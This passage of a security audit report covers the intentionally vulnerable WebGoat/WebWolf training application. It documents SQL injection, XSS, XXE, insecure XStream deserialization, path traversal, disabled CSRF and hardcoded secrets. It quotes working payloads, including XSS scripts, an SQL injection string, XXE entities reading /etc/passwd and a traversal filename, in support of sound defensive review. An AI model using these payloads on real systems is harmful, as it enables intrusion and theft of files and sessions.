              .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
              .build();
        }
...
              table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: The raw JDBC exception message (which typically embeds the offending SQL text, i.e. the attacker's payload) is concatenated into an HTML fragment and returned to the browser without any output encoding. A payload such as `name=<script>alert(document.cookie)</script>` that causes a syntax error is echoed back verbatim and rendered as HTML/JS in the victim's browser, giving reflected XSS. Likewise, `generateTable()` writes database column names and values into `<th>`/`<td>` cells without escaping, so any HTML stored in the database (or injected via the SQL injection above) is executed in the browser context of the user viewing the lesson.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50`
- **CWE**: CWE-89
- **Evidence**:
```java
      String queryInjection =
          "SELECT * FROM employees WHERE last_name = '"
              + name
              + "' AND auth_tan = '"
              + auth_tan
              + "'";
      try (Connection connection = dataSource.getConnection()) {
        ...
        Statement statement = connection.createStatement(TYPE_SCROLL_SENSITIVE, CONCUR_UPDATABLE);
        SqlInjectionLesson8.log(connection, queryInjection);
        statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement that is executed with `Statement.execute()` (no parameter binding, no escaping). An attacker can break out of the quoted literal (e.g. `name = 'x' OR '1'='1`) and inject arbitrary SQL, including `UPDATE employees SET salary = ...` statements, since the statement is created with `CONCUR_UPDATABLE` and the code explicitly commits the transaction (`connection.commit()`), allowing persistent modification of database rows. The lesson's success check (John's salary raised above the max while the sum of other employees' salaries stays unchanged) confirms the intended exploitation path of modifying data via injected DML. Impact: unauthorized data modification/read of the application database.

### [MEDIUM] Reflected XSS via unescaped SQL exception message in lesson output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:85`
- **CWE**: CWE-79
- **Evidence**:
```java
      } catch (SQLException e) {
        return failed(this)
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
            .build();
      }
```
- **Explanation**: The raw SQL exception message — which embeds the attacker-controlled `name`/`auth_tan` values from the injected query — is concatenated into an HTML fragment and returned as the assignment output, which is rendered as HTML in the lesson page. Submitting a payload that triggers a syntax error containing markup (e.g. `name = <script>alert(1)</script>`) results in the script tag being echoed back into the response body and executed in the victim's browser, enabling reflected XSS (session/cookie theft, CSRF-token exfiltration). The message should be HTML-escaped (or returned as plain text) before being embedded in markup.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure deserialization of untrusted XML via XStream (potential RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:26-42`
- **CWE**: CWE-502
- **Evidence**:
```java
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      Contact contact = null;

      try {
        if (!StringUtils.isEmpty(payload)) {
          payload =
              payload
                  .replace("+", "")
                  .replace("\r", "")
                  .replace("\n", "")
                  .replace("> ", ">")
                  .replace(" <", "<");
        }
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is attacker-controlled and is passed directly to `XStream.fromXML()` with no type allow-list (`xstream.allowTypesByWildcard`/`addPermission` is never configured) and no `XStream.setupDefaultSecurity()` hardening. XStream deserialization of untrusted XML is a well-known RCE primitive: any class reachable from the configured class loader that has a dangerous side effect in its constructor, `readObject`, or a settable property (e.g. `java.lang.ProcessBuilder`-style gadgets, `javax.script.ScriptEngineManager`, JNDI/`InitialContext` lookups, or dynamic-proxy based chains) can be instantiated by the attacker. The `setClassLoader(Contact.class.getClassLoader())` call only widens the set of loadable classes to the whole application classpath, and `ignoreUnknownElements()` further suppresses errors that would otherwise abort the attack, making blind gadget chains easier to reach. The string "sanitization" performed on the payload (`+`, `\r`, `\n`, `> `, ` <` removal) is cosmetic and trivially bypassed — it does not neutralize XML entity declarations, CDATA sections, nested elements, or attribute-based payloads — so it provides no protection against the deserialization attack. The comment referencing CVE-2013-7285 confirms the intent: an attacker can craft a payload that instantiates a non-`ContactImpl` type whose `getFirstName()` triggers the gadget, causing arbitrary command execution or outbound network access (SSRF/LDAP/JNDI) with the privileges of the server process. The `catch (Exception e)` block then even returns the exception message to the client, leaking internal details.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [MEDIUM] Reflected XSS via unencoded `field1` parameter in response output
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
  cart.append("<p>We have charged credit card:" + field1 + "<br />");
```
and
```java
      if (XSS_PATTERN.test(field1)) {
        userSessionData.setValue("xss-reflected-5a-complete", "true");
        ...
            return success(this)
                .feedback("xss-reflected-5a-success-console")
                .output(cart.toString())
                .build();
```
- **Explanation**: The attacker-controlled `field1` request parameter is concatenated directly into an HTML fragment (`cart`) with no output encoding/escaping, and that fragment is returned to the client in the `output` field of the `AttackResult` response, which the WebGoat UI renders as HTML. A request such as `GET /CrossSiteScripting/attack5a?QTY1=1&QTY2=1&QTY3=1&QTY4=1&field1=<script>alert(document.cookie)</script>&field2=x` satisfies the `XSS_PATTERN` check on `field1` (the check on `field2` only guards the "wrong field" case) and causes the injected `<script>` payload to be echoed back and executed in the victim's browser in the context of the WebGoat origin. Impact: session/cookie theft, DOM manipulation, and CSRF-style actions against the authenticated victim. Note that this is the deliberately vulnerable mechanic of the XSS training lesson, so it is only exploitable in a deployment where this lesson endpoint is reachable by untrusted users (i.e. it must not be exposed in a production build); the fix in any real application is to HTML-encode all untrusted values before emitting them into an HTML response.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection via untrusted comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
  @PostMapping(path = "/xxe/blind", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
  @ResponseBody
  public AttackResult addComment(
      @RequestBody String commentStr, @AuthenticationPrincipal WebGoatUser user) {
    ...
    try {
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts a raw request body of any content type (`consumes = ALL_VALUE`) and hands the attacker-controlled string straight to an XML parser (`comments.parseXml`). The parser used by this lesson (`CommentsCache`) resolves DTDs and external entities, so a POST body such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

makes the server read local files (or perform SSRF to `http://attacker/`/WebWolf) while parsing the document. The parsed entity value is then stored as a comment and echoed back in the "Nice try, you need to send the file to WebWolf" branch, and in the blind variant the entity can be exfiltrated out-of-band to an attacker-controlled listener. Impact: arbitrary local file disclosure and SSRF from the server. Note also that `failed(this).output(e.toString())` returns raw parser exception text to the client, further aiding error-based XXE exploitation.

### [MEDIUM] Path traversal in secret file creation using unsanitized username
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:56`
- **CWE**: CWE-22
- **Evidence**:
```java
    File targetDirectory = new File(webGoatHomeDirectory, "/XXE/" + user.getUsername());
    if (!targetDirectory.exists()) {
      targetDirectory.mkdirs();
    }
    try {
      Files.writeString(new File(targetDirectory, "secret.txt").toPath(), fileContents, UTF_8);
```
- **Explanation**: The username is concatenated into a filesystem path without any normalization or containment check. A user who registers/uses a name containing path separators and `..` segments (e.g. `../../../../tmp/evil`) causes `targetDirectory` to resolve outside `webGoatHomeDirectory`, and the server writes an attacker-influenced file (`secret.txt` containing a partially attacker-known string) to an arbitrary location writable by the process. This can be used to plant files in other users' directories, in static resource folders (e.g. to serve malicious content), or in application working directories. The same unsanitized value is used as a directory key, so it also allows overwriting/colliding with other users' `XXE/<user>` directories.

### [LOW] Assignment bypass through empty-string comparison when no secret is registered
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71-75`
- **CWE**: CWE-697
- **Evidence**:
```java
    var fileContentsForUser = userToFileContents.getOrDefault(user, "");

    // Solution is posted by the user as a separate comment
    if (commentStr.contains(fileContentsForUser)) {
      return success(this).build();
    }
```
- **Explanation**: When the per-user map has no entry (i.e. the lesson was never initialized for that principal, or the entry was removed), the fallback secret is the empty string. `String.contains("")` always returns `true`, so any request body — even an empty one — is graded as a successful exploit and returns `success(this)`. This is an authentication/authorization-adjacent logic flaw: the endpoint's success check is trivially satisfied for principals without an initialized secret, allowing the assignment to be solved without performing the XXE at all.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection — external DTD/entity resolution left enabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The XML is fully attacker-controlled (a posted comment). The `XMLInputFactory` is created with default settings, which means `javax.xml.stream.supportDTD` and `javax.xml.stream.isSupportingExternalEntities` are `true`. The only protection is the `securityEnabled` flag, and the code explicitly documents that the protection is "disabled for now" (`// TODO fix me disabled for now.`), so any call path that passes `securityEnabled = false` parses the payload with external entity resolution active. A payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE c [ <!ENTITY x SYSTEM "file:///etc/passwd"> ]>
<comment><text>&x;</text></comment>
```

makes the parser fetch the local file (or an internal URL, enabling SSRF) and inline the content into the unmarshalled `Comment`, which is then returned to the client — classic local file disclosure / SSRF. The flag-based design means the security posture depends on every caller remembering to pass `true`; the safe default should be to harden the factory unconditionally and only relax it in the deliberately vulnerable lesson endpoint.

### [MEDIUM] Incomplete XXE hardening: DTD support and external entity resolution never disabled
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:71-79`
- **CWE**: CWE-776 / CWE-611
- **Evidence**:
```java
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: Even on the "secure" branch the parser is not actually hardened: `XMLInputFactory.SUPPORT_DTD` and `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES` are never set to `false`, and `XMLConstants.ACCESS_EXTERNAL_DTD` is not a property guaranteed to be honoured by every StAX implementation (non-JDK implementations such as Woodstox throw `IllegalArgumentException` for it, and the JDK implementation still keeps DTD processing enabled). Consequences: (1) internal entity expansion remains possible, allowing a "billion laughs" style entity-expansion DoS (CWE-776) against the server thread; (2) any implementation that ignores/rejects the property silently leaves full external-entity resolution enabled. The robust fix is to explicitly disable DTD support and external entities on the factory, and to configure the `XMLReader`/`SAXSource` with `http://apache.org/xml/features/disallow-doctype-decl` or `external-general-entities=false` / `external-parameter-entities=false`.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection via insecure XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
    if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
      try {
        Comment comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint takes the raw request body and hands it to `comments.parseXml(commentStr, false)` with the "secure" flag explicitly set to `false`, i.e. the vulnerable parsing mode. The request body is fully attacker-controlled and the only gate is the `Content-Type` header, which the attacker also controls (e.g. `Content-Type: application/xml`). The lesson hints (`xxe.hints.content.type.xxe.*`) confirm the intended attack path: an attacker posts a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<comment><text>&xxe;</text></comment>
```

Because the DOCTYPE/external entity declarations are not disabled, the parser resolves the SYSTEM entity, reading local files (and, if external entity resolution is permitted, performing SSRF to internal hosts / `http://` URIs) and embedding the result into the `Comment` object, which is then stored and echoed back to the attacker. Impact: arbitrary local file disclosure and server-side request forgery. The fix is to disable DOCTYPE declarations and external general/parameter entities on the `DocumentBuilderFactory` (or use a hardened parser) before parsing untrusted input.

### [LOW] Internal stack trace / implementation details disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66`
- **CWE**: CWE-209
- **Evidence**:
```java
        } catch (Exception e) {
          String error = ExceptionUtils.getStackTrace(e);
          attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
        }
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML is caught and its full stack trace (class names, package layout, library versions, file paths, and the offending XML content) is serialized into the HTTP response body. This hands the attacker internal implementation details that materially assist further attacks (identifying the XML library and version for known parser exploits, revealing internal package structure, and disclosing local file paths). The exception message should be logged server-side only, and the client should receive a generic error message.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via insecure XML parsing of user-supplied payload
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
      try {
        var comment = comments.parseXml(commentStr, false);
        comments.addComment(comment, user, false);
```
and the endpoint contract:
```java
    @PostMapping(path = "/xxe/simple", consumes = ALL_VALUE, produces = APPLICATION_JSON_VALUE)
    @ResponseBody
    public AttackResult createNewComment(
        @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
```
- **Explanation**: The controller takes the raw request body as an arbitrary XML string and hands it to `comments.parseXml(commentStr, false)`. The `false` argument explicitly selects the *insecure* parsing mode (no disabling of external general/parameter entities, no `FEATURE_SECURE_PROCESSING`, no `disallow-doctype-decl`), so the underlying `DocumentBuilderFactory`/`SAXParser` resolves external entities. Any authenticated user can POST a payload such as:

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<comment><text>&xxe;</text></comment>
```

The resolved entity content is stored in the comment text and echoed back in the `AttackResult` output (and persisted via `addComment`), yielding arbitrary local file disclosure (`/etc/passwd`, `file:///proc/self/environ`, application config with DB credentials). Because `SYSTEM` entities may also point at `http://`/`https://` URLs, the same primitive gives an SSRF oracle: the attacker controls the outbound request target and can reach internal-only services (cloud metadata endpoints such as `http://169.254.169.254/latest/meta-data/`, internal admin panels) and use `file:` for local enumeration. The lesson even ships a ready-made DTD template (`getSampleDTDFile()`, lines 82-89) that chains a file read into an out-of-band `http://` request to exfiltrate the content. The endpoint must reject DOCTYPE declarations / disable external entity resolution before parsing untrusted input.

### [MEDIUM] Full stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: When parsing fails, the complete exception stack trace — including internal package names, class/method names, file paths of the deployment, and library versions — is serialized into the HTTP response body. This is returned to any caller who can reach the endpoint and materially assists an attacker in fingerprinting the stack (Spring/Jackson/Xerces versions, absolute filesystem paths) to select known-vulnerable parsers or craft follow-on attacks. Only a generic error message should be returned to the client; details belong in server-side logs.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via unsanitized original filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
      var destinationDir = new File(fileLocation, username);
      destinationDir.mkdirs();
      // DO NOT use multipartFile.transferTo(), see
      // https://stackoverflow.com/questions/60336929/java-nio-file-nosuchfileexception-when-file-transferto-is-called
      try (InputStream is = multipartFile.getInputStream()) {
        var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
        Files.deleteIfExists(destinationFile);
        Files.copy(is, destinationFile);
      }
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (it is the `filename=` value of the multipart part, taken verbatim from the request). It is used directly in `Path.resolve(...)` with no normalization or containment check. A request such as:

```
POST /fileupload
Content-Disposition: form-data; name="file"; filename="../../../../tmp/evil.sh"
```
resolves to a path outside `fileLocation/<username>`, and `Files.deleteIfExists()` + `Files.copy()` will create/overwrite arbitrary files writable by the WebGoat process (e.g. dropping a webshell into the served web root, overwriting configuration, or writing to any location reachable by the service account). An absolute filename (`filename="/etc/cron.d/x"`) makes `Path.resolve()` return the absolute path, giving the same arbitrary-write primitive. The fix is to strip any path components from the client-supplied name (e.g. `Paths.get(name).getFileName()`), validate it against a safe pattern, and verify that the normalized target still starts with the intended destination directory.

### [LOW] Internal filesystem path disclosure
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63`
- **CWE**: CWE-200
- **Evidence**:
```java
    @RequestMapping(
        path = "/file-server-location",
        consumes = ALL_VALUE,
        produces = MediaType.TEXT_PLAIN_VALUE)
    @ResponseBody
    public String getFileLocation() {
      return fileLocation;
    }
```
- **Explanation**: This endpoint returns the absolute server-side directory used to store uploaded files as plain text. It discloses internal filesystem layout and deployment details (base directory, OS/user naming conventions) to any user able to reach the endpoint, which aids further attacks such as the path traversal above. The value should not be exposed to clients, or the endpoint should be restricted to an administrative role.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Static resource handler exposes local filesystem contents (arbitrary file read / insecure resource location)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
  @Value("${webwolf.fileserver.location}")
  private String fileLocation;

  @Override
  public void addResourceHandlers(ResourceHandlerRegistry registry) {
    registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` URL space is mapped directly onto the local filesystem with a hard-coded `file:///` scheme prefix and no validation of the configured `fileLocation` value. Two concrete consequences:

  1. **Filesystem-root mapping:** the literal `file:///` prefix assumes `fileLocation` is an absolute path. If the property is left relative or empty (e.g. `webwolf.fileserver.location=` or a relative value such as `files`), the resolved location becomes `file:///` — i.e. the root of the filesystem — and the handler will serve any readable file on the host (`/etc/passwd`, `application.properties`/`application.yml` containing database credentials and secret keys, `/proc/self/environ`, private keys, etc.) to anyone who can reach `/files/<path>`. The `@PostConstruct` `createDirectory()` method even creates the directory when it does not exist, so a relative/empty value silently succeeds instead of failing fast.
  2. **Directory-wide exposure:** even with an absolute path, the whole content of the file-server directory is published over HTTP. Any file placed there (including files uploaded by other users through the WebWolf upload endpoint, or any application artefact that happens to live in the same directory) is retrievable without any per-file ownership or authorization check — the only gate is the coarse interceptor, which is not a per-resource authorization decision.

  Because the handler is a `ResourceHttpRequestHandler`, requests are served straight from disk with the process' own privileges, so the impact is disclosure of server-side files and secrets. The location should be validated (must be an absolute, dedicated, non-sensitive directory) and the resource location built with `PathResourceResolver`/explicit containment checks rather than string concatenation with a hard-coded `file:///` prefix.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [MEDIUM] Cross-Site Request Forgery protection disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is explicitly turned off for the whole application. Any state-changing endpoint reachable by a logged-in user (e.g. `/requests`, `/files`, WebWolf configuration/email endpoints) can be triggered by a malicious third-party site the victim visits, because the browser automatically attaches the session cookie to the cross-site request and no anti-CSRF token is validated. An attacker can therefore perform actions on behalf of the victim (submit requests, upload/modify files, change settings) without the victim's knowledge. CSRF should be enabled with a `CookieCsrfTokenRepository` (and the AJAX endpoints updated to send the `X-XSRF-TOKEN` header) instead of being disabled globally.

### [HIGH] Plaintext password storage using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84`
- **CWE**: CWE-261 / CWE-328
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: The password encoder bean is `NoOpPasswordEncoder`, meaning passwords are compared and stored in clear text (no hashing, no salt). Consequences: (1) any database dump, backup, or SQL-injection read of the `users` table immediately discloses every user's plaintext password; (2) because the same password is reused by users across services, credential stuffing against other systems becomes trivial; (3) passwords are transmitted/stored without any cryptographic protection at rest. A strong, salted adaptive hash (e.g. `BCryptPasswordEncoder` / `DelegatingPasswordEncoder` with Argon2id) should be used instead.

### [MEDIUM] Unauthenticated access to file upload/download and request endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Broad `permitAll()` rules expose the file-upload endpoint (`/fileupload/**`), the file-serving endpoint (`/files/**`) and the request-creation endpoint (`POST /requests`) to anonymous users. If the application relies on the WebWolf session for authorization on these paths (or if the token/email-link check can be bypassed, replayed, or is not bound to a single request), any unauthenticated attacker can upload arbitrary content to the server and read back files belonging to other users, and can inject spoofed requests into the victim application. Authorization for these resources should be enforced explicitly (e.g. ownership checks on the file id / token) rather than by blanket `permitAll()` rules; at minimum the wildcard `/fileupload/**` and `/files/**` should be narrowed to the specific, token-validated resources.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [MEDIUM] Stack traces exposed to unauthenticated clients on every error
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: `include-stacktrace=always` makes Spring Boot serialize the full exception stack trace (including exception messages, class/package names, and frequently file paths, SQL statements or framework internals) into the HTTP error response body for any error, including 404/500 responses returned to unauthenticated users. An attacker can trigger errors (malformed input, invalid URLs, type mismatches) and harvest the trace to map internal classes, library versions, SQL queries and absolute filesystem paths, which greatly assists further exploitation (e.g. identifying deserialization gadgets or vulnerable dependency versions). It should be `never` (or `on-param` at most) in a deployed configuration.

### [MEDIUM] Hardcoded default password for the TLS private key store
- **File**: `src/main/resources/application-webgoat.properties:12-15`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-type=${WEBGOAT_KEYSTORE_TYPE:PKCS12}
server.ssl.key-store=${WEBGOAT_KEYSTORE:classpath:goatkeystore.pkcs12}
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
server.ssl.key-alias=${WEBGOAT_KEY_ALIAS:goat}
```
- **Explanation**: The keystore password falls back to the literal value `password` whenever the `WEBGOAT_KEYSTORE_PASSWORD` environment variable is not set. The keystore itself is a classpath resource (`goatkeystore.pkcs12`), i.e. it is shipped inside the application artifact and is therefore readable by anyone who obtains the JAR/image or the source tree. Combined with the well-known default password, this yields the server's TLS private key, enabling impersonation of the server, decryption of TLS traffic and man-in-the-middle attacks against clients that trust the certificate. The default should be removed so the application fails fast without an explicitly supplied secret.

### [MEDIUM] Sensitive management endpoints (env, configprops) exposed over HTTP
- **File**: `src/main/resources/application-webgoat.properties:80-82`
- **CWE**: CWE-215
- **Evidence**:
```
management.health.db.enabled=true
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health,configprops
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints publishes the effective `Environment` and the bound `@ConfigurationProperties` to any client that can reach the management port. These endpoints disclose resolved configuration values, including the keystore password, the OAuth2 client id/secret, datasource connection strings and internal host/port topology; `show-details=always` additionally leaks database connectivity details and component versions in the health report. If the management endpoints are reachable (same port by default, or exposed through a reverse proxy/port-forward in the Docker deployment), an attacker can enumerate secrets and internal infrastructure without any authentication. Exposure should be restricted to `health` (with `show-details=never`) or placed behind authentication and a separate, non-routable management port.

### [LOW] Default OAuth2 client secret embedded in configuration
- **File**: `src/main/resources/application-webgoat.properties:84-85`
- **CWE**: CWE-798
- **Evidence**:
```
spring.security.oauth2.client.registration.github.client-id=${WEBGOAT_OAUTH_CLIENTID:dummy}
spring.security.oauth2.client.registration.github.client-secret=${WEBGOAT_OAUTH_CLIENTSECRET:dummy}
```
- **Explanation**: The GitHub OAuth2 client secret silently falls back to the placeholder `dummy` when the environment variable is absent. If the application is started without configuration, the GitHub login registration is registered with a publicly known secret, so an attacker can forge OAuth2 authorization codes / token exchanges for that client id and impersonate the application in the OAuth2 flow, potentially obtaining user tokens or bypassing the intended GitHub authentication path. The property should have no default so startup fails when the secret is missing.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-312 (Cleartext Storage of Sensitive Information)
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The account password for the `Jerry` user is embedded verbatim in a publicly served static JavaScript asset. Anyone who can fetch the lesson page (or the JAR/resource bundle) recovers the credential and can authenticate against `JWT/refresh/login` directly, obtaining a valid access/refresh token pair and full access to the lesson account. Credentials must never be shipped to the client; the login call should be performed server-side or via a real user authentication flow.

### [MEDIUM] Authentication tokens stored in localStorage (exposed to XSS / any script on the origin)
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13`
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information)
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
and
```javascript
headers_to_set['Authorization'] = 'Bearer ' + localStorage.getItem('access_token');
```
- **Explanation**: `localStorage` is origin-wide and readable by every script running on the page. Any XSS flaw, injected third-party script, or malicious browser extension on the same origin can silently read both the access token and the long-lived refresh token and exfiltrate them, enabling full session hijacking and token replay until expiry. Tokens should be kept in `HttpOnly`, `Secure`, `SameSite` cookies (or held in memory only) so that client-side script cannot access them.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS: untrusted server response injected via `.html()`
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:173`
- **CWE**: CWE-79
- **Evidence**:
```javascript
  renderFeedback: function (feedback) {
      var s = this.removeSlashesFromJSON(feedback);
      this.$curFeedback.html(polyglot.t(s) || "");
      this.$curFeedback.show(400)

  },

  renderOutput: function (output) {
      var s = this.removeSlashesFromJSON(output);
      this.$curOutput.html(polyglot.t(s) || "");
      this.$curOutput.show(400)
  },
```
- **Explanation**: The `feedback` and `output` fields are taken verbatim from the JSON response of the attack endpoint (`$.ajax(...).then(function (data) { self.onSuccessResponse(data, ...) })`) and written straight into the DOM with jQuery's `.html()`, which parses and executes HTML/script content. `polyglot.t()` is only a translation helper and performs no escaping/sanitization, and `removeSlashesFromJSON()` merely strips backslash escapes, which actually *helps* an attacker smuggle raw markup through. Any lesson endpoint whose response echoes attacker-supplied input (e.g. a name, comment, or header value submitted by the user in the attack form) will therefore be reflected into the page as live HTML. An attacker who can influence the response body — either directly (self-XSS style lessons) or via a stored value (e.g. a comment persisted and later echoed back by the server) — can inject `<img src=x onerror=...>` or `<script>` payloads that execute in the victim's authenticated WebGoat session, allowing session/token theft, CSRF-token exfiltration, or arbitrary actions performed as the victim. The same unsanitized `.html()` sink pattern is also used for lesson content (`this.$el.find('.lesson-content').html(this.model.get('content'))`, line 47) and the test helper `showTestParam` (line 216), so any injection in stored lesson content is likewise executed. Fix: insert the response text as text (`.text(...)`) or sanitize with a strict HTML sanitizer before rendering.
